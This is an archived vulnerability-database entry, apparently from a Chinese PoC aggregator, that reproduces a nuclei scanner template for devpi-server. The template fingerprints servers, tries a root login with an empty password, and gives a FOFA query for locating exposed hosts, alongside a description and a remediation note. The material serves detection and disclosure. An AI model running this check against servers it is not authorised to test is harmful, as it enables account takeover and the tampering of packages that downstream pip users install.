---
title: 'devpi-default-login: devpi - Default Login'
cve: ''
severity: 高危
type: ''
vendor: devpi
product: devpi-server
published: '2026-12-04'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/devpi-default-login.yaml
biupoc_url: https://poc.biu.life/ti/KVuRJME3qV2fayfwpSEjzZQzas2ukiw-tT1n4_BbHGyPRYb4Ffw4v74aP1gF1Spza_Lvcrhg4t2A
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/devpi-default-login.yaml
---

# devpi-default-login: devpi - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KVuRJME3qV2fayfwpSEjzZQzas2ukiw-tT1n4_BbHGyPRYb4Ffw4v74aP1gF1Spza_Lvcrhg4t2A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：devpi-server
- **收录日期**：2026-12-04
- **PoC 状态**：Public

## 描述

devpi-server creates the root user with an empty password when the server directory is initialized without --root-passwd. Anyone who logs in as root with that empty password can create users and indexes, change who may upload to each index, and upload or replace the packages that pip clients install from the server.

## PoC

```yaml
id: devpi-default-login

info:
  name: devpi - Default Login
  author: franco944796
  severity: high
  description: |
    devpi-server creates the root user with an empty password when the server directory is initialized without --root-passwd. Anyone who logs in as root with that empty password can create users and indexes, change who may upload to each index, and upload or replace the packages that pip clients install from the server.
  remediation: |
    Set a strong root password (devpi-init --root-passwd, or devpi user -m root password=...) and start devpi-server with --restrict-modify to limit who can create and modify users and indexes.
  reference:
    - https://github.com/devpi/devpi/blob/main/doc/quickstart-server.rst
    - https://github.com/devpi/devpi/blob/main/server/devpi_server/config.py
  classification:
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 2
    vendor: devpi
    product: devpi-server
    fofa-query: header="X-Devpi-Server-Version"
  tags: devpi,pypi,default-login

variables:
  username: "root"
  password: ""

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json

    matchers:
      - type: dsl
        dsl:
          - 'contains(to_lower(header), "x-devpi-server-version")'
        internal: true

  - raw:
      - |
        POST /+login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        Accept: application/json

        {"user":"{{username}}","password":"{{password}}"}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "json")'
          - 'contains_all(body, "login successful", "proxyauth")'
        condition: and
# digest: 4b0a00483046022100d82995947430dfe79804e2857821a10f2bf65298242e0817479d2d572a0ed301022100c34a738bbe03e99965082b009acdd45c8f6ff2cb9eb997207eafec823d4d5097:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_devpi-default-login-devpi-default-login.yaml`](../../pocs/2026/2026_devpi-default-login-devpi-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/devpi-default-login.yaml
